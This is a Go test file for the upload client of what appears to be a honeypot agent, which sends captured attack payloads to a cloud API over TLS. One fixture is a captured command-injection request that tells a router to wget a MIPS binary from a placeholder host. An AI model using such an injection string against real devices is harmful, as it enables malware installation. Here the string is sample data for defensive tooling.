package cloud

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"testing"

	"github.com/tarpit-pro/tarpit-agent/internal/token"
)

// tlsClient points a client at a TLS test server through the same TLS-only
// transport production uses.
func tlsClient(srv *httptest.Server) *Client {
	c := NewClient(&token.Token{APIURL: srv.URL, Secret: "s3cret"})
	c.httpClient.Transport = newSecureTransport(srv.Client().Transport)
	return c
}

func TestUploadPayloadSendsBytesHashAndAuth(t *testing.T) {
	body := []byte("GET /board.cgi?cmd=wget+http://203.0.113.7/mips HTTP/1.1\r\n\r\n")
	sum := sha256.Sum256(body)
	var gotPath, gotHash, gotAuth, gotName string
	var gotBody []byte
	srv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotPath, gotHash, gotAuth, gotName = r.URL.Path, r.Header.Get("X-Payload-SHA256"), r.Header.Get("Authorization"), r.Header.Get("X-Payload-Name")
		gotBody, _ = io.ReadAll(r.Body)
		w.WriteHeader(http.StatusCreated)
	}))
	defer srv.Close()

	p := filepath.Join(t.TempDir(), "a.bin")
	os.WriteFile(p, body, 0o600)
	c := tlsClient(srv)
	if err := c.UploadPayload(context.Background(), "6f1c2b8e-1d3a-4c5e-9f00-000000000001", 2, "upload.bin", p); err != nil {
		t.Fatal(err)
	}
	if gotPath != "/v1/agent/payloads/6f1c2b8e-1d3a-4c5e-9f00-000000000001/2" || gotName != "upload.bin" || gotHash != hex.EncodeToString(sum[:]) ||
		gotAuth != "Bearer s3cret" || string(gotBody) != string(body) {
		t.Fatalf("path %q hash %q auth %q body %d bytes", gotPath, gotHash, gotAuth, len(gotBody))
	}
}

func TestUploadPayloadClassifiesFailures(t *testing.T) {
	for status, permanent := range map[int]bool{422: true, 409: true, 413: true, 401: false, 429: false, 503: false, 404: false, 405: false} {
		srv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { w.WriteHeader(status) }))
		p := filepath.Join(t.TempDir(), "a.bin")
		os.WriteFile(p, []byte("x"), 0o600)
		err := tlsClient(srv).UploadPayload(context.Background(), "id", 0, "transcript", p)
		srv.Close()
		var rejected ErrPayloadRejected
		if err == nil || errors.As(err, &rejected) != permanent {
			t.Errorf("HTTP %d: err %v, want permanent=%t", status, err, permanent)
		}
	}
}

func TestUploadPayloadRefusesPlainHTTP(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		t.Error("payload reached a plain-HTTP server")
	}))
	defer srv.Close()
	p := filepath.Join(t.TempDir(), "a.bin")
	os.WriteFile(p, []byte("x"), 0o600)
	if err := NewClient(&token.Token{APIURL: srv.URL, Secret: "s"}).UploadPayload(context.Background(), "id", 0, "transcript", p); err == nil {
		t.Fatal("upload over plain HTTP succeeded")
	}
}
